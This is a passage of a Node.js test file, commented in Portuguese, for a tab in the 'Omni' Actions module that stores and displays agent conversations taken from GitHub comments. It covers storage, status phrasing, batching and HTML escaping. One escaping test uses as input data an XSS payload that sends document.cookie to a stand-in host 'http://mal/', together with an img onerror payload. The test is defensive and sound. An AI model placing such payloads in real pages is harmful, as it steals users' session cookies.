// Lote 10 — a aba "Conversas" da janela do Actions: o dado, a situação e o texto (porte do Oracle para o
// módulo Actions nativo do Omni, 22/12/2026).
//
// O que estes testes fecham:
//  1. a vigia grava o que os agentes disseram (actions.db), com o id do comentário como chave;
//  2. "situação" é conta do servidor, numa função PURA — a tela só desenha a frase;
//  3. o texto é de fora: entra como TEXTO no banco e sai ESCAPADO no HTML (nada de <script> vivo);
//  4. a rota de gravar é só da ponte; a de ler é de qualquer escopo (a ilha lê com o token da tela).
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { randomBytes } from 'node:crypto'
import { readFileSync } from 'node:fs'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { request } from 'node:http'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'

import { abrirBanco } from '../runtime/casa/banco.mjs'
import { MIGRACOES_ACTIONS } from '../runtime/casa/esquemas.mjs'
import { importarActions } from '../runtime/actions/importar.mjs'
import { criarExecucao, atualizarExecucao } from '../runtime/actions/execucoes.mjs'
import {
  frasesDoEvento, gravarConversas, listarConversas, situacaoDaExecucao, situacaoDaMensagem, textoLimpo
} from '../runtime/actions/conversas.mjs'
import { canaisParaGravar, LIMITE_TEXTO_CONVERSA } from '../runtime/actions/ponte/rick.mjs'
import { LIMITE_CORPO, criarApiOmni } from '../runtime/casa/api-omni.mjs'
import { criarActions } from '../runtime/actions/rotas.mjs'
import { lotesDoRetrato } from '../runtime/actions/ponte/ponte.mjs'

const REPO = fileURLToPath(new URL('..', import.meta.url))
const AGORA = new Date(2026, 11, 16, 14, 0).getTime()
const min = (n) => n * 60_000
const PROJETOS = `# Projetos

## Omni
**Pasta:** —
**Fase:** construção
**Plano de origem:** —
**Ideias ligadas:** —
**Entregas:**
- [ ] tela — 30/12/2026
`

function comCasa(uso, { agora = AGORA } = {}) {
  const pasta = mkdtempSync(join(tmpdir(), 'oraculo-conversas-'))
  const raiz = join(pasta, 'Actions')
  let db
  try {
    mkdirSync(join(raiz, 'pontos'), { recursive: true })
    writeFileSync(join(raiz, 'projetos.md'), PROJETOS)
    db = abrirBanco(join(pasta, 'oraculo.db'), MIGRACOES_ACTIONS)
    importarActions(db, { raiz, agora, maquina: 'teste' })
    const ponte = { ator: 'ponte', raiz, agora, maquina: 'teste' }
    return uso({ db, raiz, pasta, ponte })
  } finally {
    db?.close()
    rmSync(pasta, { recursive: true, force: true })
  }
}

// o retrato como a vigia manda: canal + mensagens já com autor e destinatários resolvidos
const canal = (sobre = {}) => ({
  issue: 11,
  tipo: 'conversa',
  titulo: 'Conversa dos agentes',
  url: 'https://github.com/x/y/pull/11',
  autor: null,
  fechada: false,
  completo: true,
  mensagens: [],
  ...sobre
})
const msg = (id, sobre = {}) => ({ id: String(id), autor: 'Rick', para: [], texto: 'oi', em: AGORA - min(10), ...sobre })

// ── 1. o dado ────────────────────────────────────────────────────────────────────────────────────────

test('CONVERSAS: a vigia grava canal e mensagens, e o id do comentário é a chave', () => {
  comCasa(({ db, ponte }) => {
    const retrato = [canal({
      autor: 'Rick',
      mensagens: [
        msg(501, { autor: 'Rick', para: ['Trama'], texto: 'Rick · para: Trama\nvocê viu a planilha?', em: AGORA - min(30) }),
        msg(502, { autor: 'Trama', para: ['Omni'], texto: 'Trama · para: Omni\nme diz o estado do lote', em: AGORA - min(5) })
      ]
    })]
    assert.deepEqual(gravarConversas(db, ponte, { canais: retrato }), { canais: 1, mensagens: 2, apagadas: 0 })
    // segunda volta com o MESMO retrato: nada nasce de novo
    assert.deepEqual(gravarConversas(db, ponte, { canais: retrato }), { canais: 1, mensagens: 0, apagadas: 0 })
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas').get().n, 2)
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas_canais').get().n, 1)
    const l = db.prepare('SELECT * FROM _conversas WHERE id = ?').get('502')
    assert.equal(l.autor, 'Trama')
    assert.equal(l.para, 'Omni')
    assert.equal(l.editado_em, null)
    assert.equal(l.apagado_em, null)
  })
})

test('CONVERSAS: edição atualiza o texto, e comentário sumido do GitHub fica marcado como apagado', () => {
  comCasa(({ db, ponte }) => {
    const antes = canal({ mensagens: [msg(501, { texto: 'a data é 18/12' }), msg(502, { autor: 'Trama', texto: 'anotado' })] })
    gravarConversas(db, ponte, { canais: [antes] })
    const depois = { ...ponte, agora: AGORA + min(1) }
    const conta = gravarConversas(db, depois, {
      canais: [canal({ mensagens: [msg(501, { texto: 'a data é 20/12 (corrigi)' })] })]
    })
    assert.deepEqual(conta, { canais: 1, mensagens: 1, apagadas: 1 })
    const editada = db.prepare('SELECT texto, editado_em, apagado_em FROM _conversas WHERE id = ?').get('501')
    assert.equal(editada.texto, 'a data é 20/12 (corrigi)')
    assert.equal(editada.editado_em, AGORA + min(1))
    assert.equal(editada.apagado_em, null)
    assert.equal(db.prepare('SELECT apagado_em FROM _conversas WHERE id = ?').get('502').apagado_em, AGORA + min(1))
    // texto igual numa terceira volta não carimba edição de novo
    gravarConversas(db, { ...ponte, agora: AGORA + min(2) }, { canais: [canal({ mensagens: [msg(501, { texto: 'a data é 20/12 (corrigi)' })] })] })
    assert.equal(db.prepare('SELECT editado_em FROM _conversas WHERE id = ?').get('501').editado_em, AGORA + min(1))
  })
})

test('CONVERSAS: retrato incompleto (página cheia do GitHub) nunca apaga o que não veio', () => {
  comCasa(({ db, ponte }) => {
    gravarConversas(db, ponte, { canais: [canal({ mensagens: [msg(501), msg(502, { autor: 'Trama' })] })] })
    const conta = gravarConversas(db, { ...ponte, agora: AGORA + min(1) }, {
      canais: [canal({ completo: false, mensagens: [msg(502, { autor: 'Trama' })] })]
    })
    assert.deepEqual(conta, { canais: 1, mensagens: 0, apagadas: 0 })
    assert.equal(db.prepare('SELECT apagado_em FROM _conversas WHERE id = ?').get('501').apagado_em, null)
  })
})

test('CONVERSAS: gravar é só da ponte, e a tela não grava', () => {
  comCasa(({ db, ponte }) => {
    assert.throws(() => gravarConversas(db, { ...ponte, ator: 'tela' }, { canais: [canal()] }), /só pela vigia/)
    assert.throws(() => gravarConversas(db, ponte, { canais: [canal({ tipo: 'fofoca' })] }), /tipo/)
    assert.throws(() => gravarConversas(db, ponte, { canais: [canal({ issue: 0 })] }), /issue/)
  })
})

test('ESQUEMA: o actions.db nasce com as conversas, guarda o que a vigia mandou e sobrevive à cópia e volta', () => {
  const pasta = mkdtempSync(join(tmpdir(), 'omni-actions-esquema-'))
  const raiz = join(pasta, 'Actions')
  const arquivo = join(pasta, 'actions.db')
  try {
    mkdirSync(join(raiz, 'pontos'), { recursive: true })
    writeFileSync(join(raiz, 'projetos.md'), PROJETOS)
    const todas = MIGRACOES_ACTIONS
    assert.deepEqual([todas.at(-1).versao, todas.at(-1).nome], [1, 'actions nativo do omni'], 'a v1 é o topo')

    const hoje = abrirBanco(arquivo, todas)
    importarActions(hoje, { raiz, agora: AGORA, maquina: 'teste' })
    criarExecucao(hoje, { ator: 'ponte', raiz, agora: AGORA, maquina: 'teste' },
      { projeto: 'Omni', titulo: 'antes da cópia', instrucao: '[rick] issue #7 — u\narruma a coluna' })
    const antes = hoje.prepare('SELECT count(*) AS n FROM documentos').get().n
    gravarConversas(hoje, { ator: 'ponte', raiz, agora: AGORA, maquina: 'teste' }, {
      canais: [canal({ mensagens: [msg(501, { autor: 'Trama', para: ['Omni'], texto: 'Trama · para: Omni\nvai' })] })]
    })
    hoje.close()

    // a cópia (é o que um pacote faz: VACUUM INTO) e a volta: a conversa atravessa inteira
    const copia = join(pasta, 'copia.db')
    const origem = abrirBanco(arquivo, todas)
    origem.prepare('VACUUM INTO ?').run(copia)
    origem.close()
    const volta = abrirBanco(copia, todas)
    try {
      // `{ ...linha }`: o node:sqlite devolve objeto sem protótipo, e o deepEqual estrito compara protótipo
      assert.deepEqual({ ...volta.prepare('SELECT versao, nome FROM _migracoes ORDER BY versao DESC').get() }, { versao: 1, nome: 'actions nativo do omni' })
      assert.deepEqual(volta.prepare('SELECT id, issue, autor, para, texto FROM _conversas').all().map((l) => ({ ...l })),
        [{ id: '501', issue: 11, autor: 'Trama', para: 'Omni', texto: 'Trama · para: Omni\nvai' }])
      assert.equal(volta.prepare('SELECT count(*) AS n FROM documentos').get().n, antes)
      assert.equal(listarConversas(volta, { agora: AGORA }).canais.length, 1, 'do outro lado a aba lê igual')
    } finally {
      volta.close()
    }
  } finally {
    // no Windows o WAL recém-fechado pode segurar a pasta por um instante; o retry evita o EPERM
    rmSync(pasta, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
})

// ── 2. a situação, em função pura ────────────────────────────────────────────────────────────────────

test('SITUAÇÃO: a frase de cada mensagem sai de uma função pura, sem banco nem relógio de fora', () => {
  const base = { autor: 'Trama', para: ['Omni'], em: AGORA - min(3) }
  const casos = [
    // sem destinatário é aviso: não espera ninguém
    [{ mensagem: { ...base, para: [] } }, { espera: null, frase: 'aviso, não espera resposta' }],
    // dirigida a outro agente: espera ELE, e a resposta dele fecha a conta
    [{ mensagem: { autor: 'Rick', para: ['Trama'], em: AGORA - min(3) } }, { espera: 'Trama', frase: 'esperando Trama há 3 min' }],
    [{ mensagem: { autor: 'Rick', para: ['Trama', 'Omni'], em: AGORA - min(3) }, resposta: { em: AGORA - min(1) } },
      { espera: null, frase: 'respondida em 2 min' }],
    // dirigida ao Omni: a execução conta o resto
    [{ mensagem: base }, { espera: 'Omni', frase: 'esperando o Omni há 3 min' }],
    [{ mensagem: base, execucao: { estado: 'na fila', criadoEm: AGORA - min(2), eventos: [] } },
      { espera: 'Omni', frase: 'na fila do Omni há 2 min' }],
    [{ mensagem: base, execucao: { estado: 'enviada', criadoEm: AGORA - min(2), destino: { nome: 'oracle' }, eventos: [] } },
      { espera: 'Omni', frase: 'o Omni está nela há 2 min' }],
    [{ mensagem: base, execucao: { estado: 'andando', criadoEm: AGORA - min(2), eventos: [{ em: AGORA - min(1), estado: 'andando', nota: 'lendo o state' }] } },
      { espera: 'Omni', frase: 'o Omni está nela há 2 min' }],
    [{ mensagem: base, execucao: { estado: 'sem sessão', criadoEm: AGORA - min(2), eventos: [] } },
      { espera: 'weriton', frase: 'na fila: nenhuma sessão do Omni aberta' }],
    [{ mensagem: base, execucao: { estado: 'bloqueada', criadoEm: AGORA - min(2), eventos: [{ em: AGORA - min(2), estado: 'bloqueada', nota: 'precisa do ok dele' }] } },
      { espera: 'weriton', frase: 'parada, esperando você: precisa do ok dele' }],
    [{ mensagem: base, execucao: { estado: 'falhou', criadoEm: AGORA - min(9), eventos: [{ em: AGORA - min(2), estado: 'falhou', nota: 'a sessão fechou no meio' }] } },
      { espera: 'weriton', frase: 'falhou: a sessão fechou no meio' }],
    // concluída, mas a resposta ainda não saiu no GitHub
    [{ mensagem: base, execucao: { estado: 'concluida', criadoEm: AGORA - min(3), eventos: [{ em: AGORA - min(1), estado: 'concluida', nota: 'o lote 9 subiu' }] } },
      { espera: null, frase: 'concluída em 2 min, respondendo' }]
  ]
  for (const [entrada, esperado] of casos) {
    assert.deepEqual(situacaoDaMensagem({ ...entrada, agora: AGORA }), esperado, JSON.stringify(entrada.execucao?.estado ?? entrada.mensagem.para))
  }
  // pura: duas chamadas iguais dão o mesmo, e a entrada não é tocada
  const entrada = { mensagem: { ...base }, agora: AGORA }
  const copia = JSON.parse(JSON.stringify(entrada))
  situacaoDaMensagem(entrada)
  assert.deepEqual(entrada, copia)
})

test('SITUAÇÃO: o tempo vira português, e a mensagem recém-chegada não diz "há 0 min"', () => {
  const dirigida = (em) => situacaoDaMensagem({ mensagem: { autor: 'Rick', para: ['Trama'], em }, agora: AGORA }).frase
  assert.equal(dirigida(AGORA - 20_000), 'esperando Trama agora mesmo')
  assert.equal(dirigida(AGORA - min(1)), 'esperando Trama há 1 min')
  assert.equal(dirigida(AGORA - min(125)), 'esperando Trama há 2 h')
  assert.equal(dirigida(AGORA - min(60 * 30)), 'esperando Trama há 1 d')
})

test('SITUAÇÃO: a linha do tempo fala do trabalho em português, sem id nem termo de dentro', () => {
  const ex = { estado: 'falhou', destino: { nome: 'oracle-3' }, eventos: [] }
  const frase = (estado, nota) => frasesDoEvento({ em: AGORA, estado, nota }, ex)
  assert.deepEqual(frase('na fila', 'aberta pela ponte (pedido de Trama)'), { texto: 'recebi', detalhe: 'aberta pela ponte (pedido de Trama)' })
  assert.deepEqual(frase('enviada', 'assumida por oracle-3'), { texto: 'com a sessão oracle-3', detalhe: 'assumida por oracle-3' })
  assert.deepEqual(frase('andando', 'lendo o state'), { texto: 'trabalhando: lendo o state', detalhe: 'lendo o state' })
  assert.deepEqual(frase('concluida', 'o lote 9 subiu'), { texto: 'concluí: o lote 9 subiu', detalhe: 'o lote 9 subiu' })
  assert.deepEqual(frase('sem sessão', ''), { texto: 'nenhuma sessão do Omni aberta', detalhe: '' })
  const longo = 'quebrou no meio do caminho porque o token da ponte venceu e ninguém percebeu a tempo, de novo, e aí a carga parou'
  // a linha mostra o motivo curto; o inteiro fica no detalhe, que abre no clique
  assert.deepEqual(frase('falhou', longo), { texto: `falhou: ${longo.slice(0, 90)}…`, detalhe: longo })
  // nada de id de execução, marca invisível ou nome de rota na frase
  for (const [estado, nota] of [['na fila', '[conversa] #11/501 — url'], ['andando', '<!-- omni:conversa/11/501 -->']]) {
    assert.doesNotMatch(frase(estado, nota).texto, /conversa\/11|<!--|v1\//)
  }
})

test('SITUAÇÃO: a execução sem mensagem (demanda da caixa) também tem a sua frase', () => {
  assert.deepEqual(situacaoDaExecucao({ estado: 'andando', criadoEm: AGORA - min(4), eventos: [{ em: AGORA - min(1), estado: 'andando', nota: 'subindo o PR' }] }, AGORA),
    { espera: 'Omni', frase: 'trabalhando: subindo o PR' })
  assert.deepEqual(situacaoDaExecucao({ estado: 'concluida', criadoEm: AGORA - min(4), eventos: [{ em: AGORA - min(1), estado: 'concluida', nota: 'feito' }] }, AGORA),
    { espera: null, frase: 'concluí: feito' })
  assert.deepEqual(situacaoDaExecucao(null, AGORA), { espera: null, frase: 'sem execução aberta' })
})

// ── 3. a lista que a tela recebe ─────────────────────────────────────────────────────────────────────

test('LISTA: conversa em cima, demandas embaixo, e a ordem é quem espera o Weriton primeiro', () => {
  comCasa(({ db, ponte, raiz }) => {
    const op = { ...ponte, ator: 'ponte', raiz }
    // três canais: a conversa (uma mensagem esperando o Omni), uma demanda andando e uma concluída
    gravarConversas(db, ponte, {
      canais: [
        canal({
          mensagens: [
            msg(501, { autor: 'Rick', para: ['Trama'], texto: 'Rick · para: Trama\nalguma novidade?', em: AGORA - min(40) }),
            msg(502, { autor: 'Trama', para: ['Rick'], texto: 'Trama · para: Rick\nsubi o relatório', em: AGORA - min(38) }),
            msg(503, { autor: 'Trama', para: ['Omni'], texto: 'Trama · para: Omni\nme diz o estado do lote', em: AGORA - min(5) })
          ]
        }),
        canal({ issue: 7, tipo: 'demanda', titulo: 'Arrumar a coluna de data', url: 'https://github.com/x/y/issues/7', autor: 'Rick', mensagens: [] }),
        canal({ issue: 6, tipo: 'demanda', titulo: 'Já feita', url: 'https://github.com/x/y/issues/6', autor: 'Rick', fechada: true, mensagens: [] })
      ]
    })
    const daConversa = criarExecucao(db, op, { projeto: 'Omni', titulo: 'Conversa', instrucao: '[conversa] #11/503 — https://github.com/x/y/pull/11#c503\n[autor] Trama\nme diz o estado do lote' })
    const daDemanda = criarExecucao(db, op, { projeto: 'Omni', titulo: 'Arrumar a coluna', instrucao: '[rick] issue #7 — https://github.com/x/y/issues/7\n[autor] Rick\narruma a coluna' })
    atualizarExecucao(db, op, daDemanda.id, { estado: 'falhou', nota: 'a sessão fechou no meio' })
    atualizarExecucao(db, op, daConversa.id, { estado: 'enviada', nota: 'assumida por oracle', destino: { nome: 'oracle' } })

    const r = listarConversas(db, { agora: AGORA })
    assert.equal(r.ok, true)
    assert.deepEqual(r.canais.map((c) => [c.tipo, c.issue, c.grupo]), [
      ['demanda', 7, 'espera-voce'],   // falhou: é o que espera ele
      ['conversa', 11, 'andando'],     // a conversa vem na frente das outras do mesmo grupo
      ['demanda', 6, 'concluida']
    ])
    assert.equal(r.esperandoVoce, 1)
    const conversa = r.canais.find((c) => c.tipo === 'conversa')
    assert.equal(conversa.quemPediu, 'Trama')
    assert.equal(conversa.paraQuem, 'Omni')
    assert.equal(conversa.agora, 'o Omni está nela agora mesmo')
    assert.equal(conversa.desde, 'há 5 min')
    // a linha do tempo mistura mensagens e eventos, em ordem, e a 1ª e a 2ª linha viram nome e destinatário
    assert.deepEqual(conversa.linha.map((i) => [i.tipo, i.texto ?? i.frase]), [
      ['mensagem', 'alguma novidade?'],
      ['mensagem', 'subi o relatório'],
      ['mensagem', 'me diz o estado do lote'],
      ['evento', 'recebi'],
      ['evento', 'com a sessão oracle']
    ])
    assert.deepEqual(conversa.linha.map((i) => i.autor ?? null), ['Rick', 'Trama', 'Trama', null, null])
    assert.deepEqual(conversa.linha.map((i) => i.paraQuem ?? null), ['Trama', 'Rick', 'Omni', null, null])
    // cada mensagem dirigida mostra a sua situação; a respondida fecha a conta
    const frases = Object.fromEntries(conversa.linha.filter((i) => i.tipo === 'mensagem').map((i) => [i.id, i.frase]))
    assert.deepEqual(frases, { 501: 'respondida em 2 min', 502: 'esperando Rick há 38 min', 503: 'o Omni está nela agora mesmo' })
    // a demanda que falhou mostra o motivo curto e guarda o detalhe
    const demanda = r.canais.find((c) => c.issue === 7)
    assert.equal(demanda.agora, 'falhou: a sessão fechou no meio')
    assert.equal(demanda.quemPediu, 'Rick')
    assert.equal(demanda.paraQuem, '—')
    assert.equal(demanda.linha.at(-1).detalhe, 'a sessão fechou no meio')
  })
})

test('LISTA: mensagem do próprio Omni é a resposta dele, e aviso sem destinatário não espera ninguém', () => {
  comCasa(({ db, ponte }) => {
    gravarConversas(db, ponte, {
      canais: [canal({
        mensagens: [
          msg(601, { autor: 'Trama', para: ['Omni'], texto: 'Trama · para: Omni\ncomo foi o lote?', em: AGORA - min(20) }),
          msg(602, { autor: 'Omni', para: ['Trama'], texto: 'Omni · o lote 9 subiu\npara: Trama\n\n<!-- omni:conversa/11/601/fim -->', em: AGORA - min(18) }),
          msg(603, { autor: null, para: [], texto: 'anotação solta, sem assinatura nenhuma', em: AGORA - min(2) })
        ]
      })]
    })
    const [c] = listarConversas(db, { agora: AGORA }).canais
    const porId = Object.fromEntries(c.linha.filter((i) => i.tipo === 'mensagem').map((i) => [i.id, i]))
    assert.equal(porId[601].frase, 'respondida em 2 min')
    assert.equal(porId[602].autor, 'Omni')
    // a marca invisível do livro-caixa não aparece na tela
    assert.equal(porId[602].texto, 'o lote 9 subiu')
    assert.equal(porId[603].autor, 'sem assinatura')
    assert.equal(porId[603].frase, 'aviso, não espera resposta')
    // a resposta do Omni foi endereçada à Trama: a bola está com ela, e o canal diz isso
    assert.equal(porId[602].frase, 'esperando Trama há 18 min')
    assert.equal(c.grupo, 'espera-agente')
    assert.equal(c.agora, 'esperando Trama há 18 min')
    assert.equal(listarConversas(db, { agora: AGORA }).esperandoVoce, 0)
  })
})

test('TEXTO: a 1ª e a 2ª linha viram nome e destinatário, e a marca do livro-caixa some', () => {
  assert.equal(textoLimpo('Trama · para: Omni\nme diz o estado'), 'me diz o estado')
  assert.equal(textoLimpo('**Rick** ·\npara: Trama, Omni\nduas linhas\ne mais uma'), 'duas linhas\ne mais uma')
  assert.equal(textoLimpo('Omni · pronto\npara: Trama\n\n<!-- omni:conversa/11/501/fim -->'), 'pronto')
  assert.equal(textoLimpo('sem assinatura nenhuma'), 'sem assinatura nenhuma')
  // "para:" que é texto de verdade fica, no meio da linha ou no começo dela: destinatário é nome de
  // agente, e "conferir a data" não é nome de ninguém
  assert.equal(textoLimpo('Rick · olha isso\nserve para: conferir a data'), 'olha isso\nserve para: conferir a data')
  assert.equal(textoLimpo('Rick · olha isso\npara: conferir a data, tem que bater com o fechamento'),
    'olha isso\npara: conferir a data, tem que bater com o fechamento')
})

// ── 4. o texto é de fora: entra como texto, sai escapado ─────────────────────────────────────────────

function carregarTela() {
  const modulo = { exports: {} }
  const semRequire = (m) => { throw new Error(`conversas.js não pode importar ${m}`) }
  const fonte = readFileSync(join(REPO, 'apps', 'omni-ilha', 'actions', 'conversas.js'), 'utf8')
  new Function('module', 'exports', 'require', fonte)(modulo, modulo.exports, semRequire)
  return modulo.exports
}

test('TEXTO DE FORA: comentário com <script> e <img onerror> entra como texto e sai escapado', () => {
  const veneno = '<script>fetch("http://mal/"+document.cookie)</script> e <img src=x onerror=alert(1)>'
  comCasa(({ db, ponte }) => {
    gravarConversas(db, ponte, {
      canais: [canal({
        titulo: '<b>título</b> de fora',
        mensagens: [msg(701, { autor: 'Trama', para: ['Omni'], texto: `Trama · para: Omni\n${veneno}`, em: AGORA - min(1) })]
      })]
    })
    // no banco, o texto é o texto: nada de escapar na gravação (escapar duas vezes é bug de outro dia)
    assert.equal(db.prepare('SELECT texto FROM _conversas WHERE id = ?').get('701').texto, `Trama · para: Omni\n${veneno}`)
    const dados = listarConversas(db, { agora: AGORA })
    assert.equal(dados.canais[0].linha[0].texto, veneno)

    const { html, esc } = carregarTela()
    assert.equal(esc('<img src=x onerror=alert(1)>'), '&lt;img src=x onerror=alert(1)&gt;')
    const saida = html(dados)
    assert.match(saida, /&lt;script&gt;/)
    assert.doesNotMatch(saida, /<script>fetch/)
    assert.doesNotMatch(saida, /<img/)
    // `onerror=` sobrevive como TEXTO dentro do balão; o que não pode é tag viva com ele
    assert.doesNotMatch(saida, /<[a-z]+[^>]*\sonerror=/i)
    assert.match(saida, /&lt;img src=x onerror=alert\(1\)&gt;/)
    assert.match(saida, /&lt;b&gt;título&lt;\/b&gt;/)
  })
})

test('TELA: a aba desenha a lista, a linha do tempo e o contador do que espera ele', () => {
  const { html, esc, modelo } = carregarTela()
  assert.equal(typeof esc, 'function')
  const dados = {
    ok: true,
    esperandoVoce: 2,
    canais: [
      { tipo: 'conversa', issue: 11, titulo: 'Conversa dos agentes', url: 'u', quemPediu: 'Trama', paraQuem: 'Omni', desde: 'há 5 min', grupo: 'andando', agora: 'o Omni está nela há 2 min', linha: [
        { tipo: 'mensagem', id: '503', autor: 'Trama', paraQuem: 'Omni', texto: 'me diz o estado', em: AGORA, frase: 'o Omni está nela há 2 min', espera: 'Omni' },
        { tipo: 'evento', estado: 'na fila', texto: 'recebi', detalhe: '', em: AGORA }
      ] },
      { tipo: 'demanda', issue: 7, titulo: 'Arrumar a data', url: 'u', quemPediu: 'Rick', paraQuem: '—', desde: 'há 1 h', grupo: 'espera-voce', agora: 'falhou: a sessão fechou', linha: [
        { tipo: 'evento', estado: 'falhou', texto: 'falhou: a sessão fechou', detalhe: 'a sessão fechou no meio da terceira volta', em: AGORA }
      ] }
    ]
  }
  const saida = html(dados)
  assert.match(saida, /Conversa dos agentes/)
  assert.match(saida, /Arrumar a data/)
  assert.match(saida, /o Omni está nela há 2 min/)
  // o contador do que espera ele vive na ABA (como Ideias e Execuções); na lista fica a seção, uma vez
  assert.equal((saida.match(/esperando você<span class="n">/g) || []).length, 1)
  assert.match(saida, /data-issue="11"/)
  assert.match(saida, /data-detalhe="a sessão fechou no meio da terceira volta"/)
  // nada de id técnico, marca invisível ou nome de rota na tela
  assert.doesNotMatch(saida, /v1\/actions|omni:conversa|\[conversa\]/)
  // modelo: a aba sabe dizer quando não tem nada
  assert.match(html({ ok: true, esperandoVoce: 0, canais: [] }), /nenhuma conversa/)
  assert.equal(typeof modelo, 'function')
})

// ── lote 11: o retrato grande pela rota de verdade, e o canal dividido ────────────────────
// a API de verdade do Omni, no 127.0.0.1, com o LIMITE_CORPO de verdade: é a única prova que vale para o
// 413. O token da ponte nasce aleatório, como no servir; o da ilha é outro.
async function comApiReal(uso) {
  const pasta = mkdtempSync(join(tmpdir(), 'omni-actions-conversas-api-'))
  const raiz = join(pasta, 'Actions')
  const env = { ...process.env, OMNI_CASA_BANCO: join(pasta, 'banco') }
  let servidor
  let leitor
  try {
    mkdirSync(join(raiz, 'pontos'), { recursive: true })
    writeFileSync(join(raiz, 'projetos.md'), PROJETOS)
    const db = abrirBanco(join(pasta, 'banco', 'actions.db'), MIGRACOES_ACTIONS)
    try { importarActions(db, { raiz, agora: AGORA, maquina: 'teste' }) } finally { db.close() }
    const token = randomBytes(32).toString('base64url')
    const actions = criarActions({ casa: pasta, env, raiz, relogio: () => AGORA, maquina: 'teste' })
    servidor = criarApiOmni({ casa: pasta, env, token: randomBytes(32).toString('base64url'), tokenPonte: token, actions, versao: 'teste' })
    await new Promise((pronto) => servidor.listen(0, '127.0.0.1', pronto))
    const porta = servidor.address().port
    const mandar = (canais) => new Promise((resolver, rejeitar) => {
      const dados = Buffer.from(JSON.stringify({ canais }))
      const r = request({
        host: '127.0.0.1',
        port: porta,
        method: 'POST',
        path: '/v1/actions/conversas',
        headers: {
          host: `127.0.0.1:${porta}`,
          authorization: `Bearer ${token}`,
          'content-type': 'application/json',
          'content-length': dados.length
        }
      }, (res) => {
        res.resume()
        res.on('end', () => resolver({ status: res.statusCode, bytes: dados.length }))
      })
      r.on('error', rejeitar)
      r.end(dados)
    })
    // uma conexão do teste ao lado da API (WAL): ela só lê o que a rota gravou e fechou
    leitor = abrirBanco(join(pasta, 'banco', 'actions.db'), MIGRACOES_ACTIONS)
    return await uso({ db: leitor, mandar })
  } finally {
    leitor?.close()
    if (servidor) { servidor.closeAllConnections(); await new Promise((r) => servidor.close(() => r())) }
    rmSync(pasta, { recursive: true, force: true, maxRetries: 10, retryDelay: 50 })
  }
}

test('LOTE 11: 145 comentários de texto longo passam pela ROTA REAL em lotes, sem 413 e sem perder nada', async () => {
  // o tamanho é o do mundo real: o Omni mediu ~456 bytes por comentário no PR da conversa, e aqui vai mais
  const recheio = 'linha de conversa com acento é ç, porque byte não é letra. '.repeat(9)
  const issues = [{
    numero: 11,
    url: 'https://github.com/x/y/pull/11',
    titulo: 'conversa dos agentes',
    corpo: 'Rick · canal',
    fechada: false,
    etiquetas: ['conversa'],
    completo: true,
    comentarios: Array.from({ length: 145 }, (_, k) => ({
      id: 500 + k,
      corpo: `Trama · para: Omni\n${recheio}#${k}`,
      em: AGORA - min(145 - k),
      app: null
    }))
  }]
  const canais = canaisParaGravar(issues)
  await comApiReal(async ({ db, mandar }) => {
    // 1) de uma vez só, como era antes do lote 11: a rota recusa, e é esse 413 que derrubava a volta inteira
    const inteiro = await mandar(canais)
    assert.ok(inteiro.bytes > LIMITE_CORPO, `o retrato inteiro tem ${inteiro.bytes} bytes`)
    assert.equal(inteiro.status, 413)
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas').get().n, 0, 'nada entrou')

    // 2) em lotes: todos passam, e o banco fica com os 145
    const lotes = lotesDoRetrato(canais)
    assert.ok(lotes.length >= 2, `${lotes.length} envio(s)`)
    for (const l of lotes) {
      const r = await mandar(l)
      assert.ok(r.bytes <= LIMITE_CORPO, `lote de ${r.bytes} bytes`)
      assert.equal(r.status, 200, `lote de ${r.bytes} bytes tomou ${r.status}`)
    }
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas').get().n, 145)
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas WHERE apagado_em IS NOT NULL').get().n, 0,
      'canal dividido não pode marcar como apagado o que foi em outro lote')
    const linha = listarConversas(db, { agora: AGORA }).canais[0].linha
    assert.equal(linha.length, 145)
    assert.equal(linha[0].texto, `${recheio}#0`)
    assert.equal(linha.at(-1).texto, `${recheio}#144`)

    // 3) a segunda rodada é muda: mesma conversa, nenhuma linha nova e nenhum carimbo de edição
    for (const l of lotes) assert.equal((await mandar(l)).status, 200)
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas').get().n, 145)
    assert.equal(db.prepare('SELECT count(*) AS n FROM _conversas WHERE editado_em IS NOT NULL').get().n, 0)
  })
})

test('LOTE 11: comentário gigante do GitHub entra cortado, e sozinho ainda cabe num corpo', async () => {
  // o GitHub aceita comentário de 65 mil caracteres — um só já passaria do corpo da API, e cortar uma
  // mensagem ao meio não existe. Então o texto é cortado na ORIGEM, na vigia, antes de virar lote.
  const gigante = 'ç'.repeat(60_000)
  const issues = [{
    numero: 11,
    url: 'https://github.com/x/y/pull/11',
    titulo: 'conversa dos agentes',
    corpo: 'Rick · canal',
    fechada: false,
    etiquetas: ['conversa'],
    completo: true,
    comentarios: [{ id: 700, corpo: `Trama · para: Omni\n${gigante}`, em: AGORA - min(2), app: null }]
  }]
  const canais = canaisParaGravar(issues)
  assert.equal(canais[0].mensagens[0].texto.length, LIMITE_TEXTO_CONVERSA, 'a vigia corta o texto')
  const lotes = lotesDoRetrato(canais)
  assert.equal(lotes.length, 1)
  await comApiReal(async ({ db, mandar }) => {
    const r = await mandar(lotes[0])
    assert.ok(r.bytes <= LIMITE_CORPO, `um comentário de 60 mil letras virou ${r.bytes} bytes`)
    assert.equal(r.status, 200)
    const [m] = listarConversas(db, { agora: AGORA }).canais[0].linha
    assert.ok(m.texto.length > 7_000 && m.texto.length < LIMITE_TEXTO_CONVERSA, `${m.texto.length} letras`)
    assert.equal(m.texto, gigante.slice(0, m.texto.length), 'cortado no fim, nunca no começo')
  })
})

test('LOTE 11: no canal dividido quem manda é a lista de ids, e só ela apaga', () => {
  comCasa(({ db, ponte }) => {
    const m = (id) => msg(id, { autor: 'Trama', para: ['Omni'], texto: `fala ${id}` })
    // volta 1, em dois pedaços: o primeiro não fecha nada, o segundo fecha com a lista INTEIRA
    gravarConversas(db, ponte, { canais: [canal({ completo: false, mensagens: [m(1), m(2)] })] })
    gravarConversas(db, ponte, { canais: [canal({ completo: true, ids: ['1', '2', '3'], mensagens: [m(3)] })] })
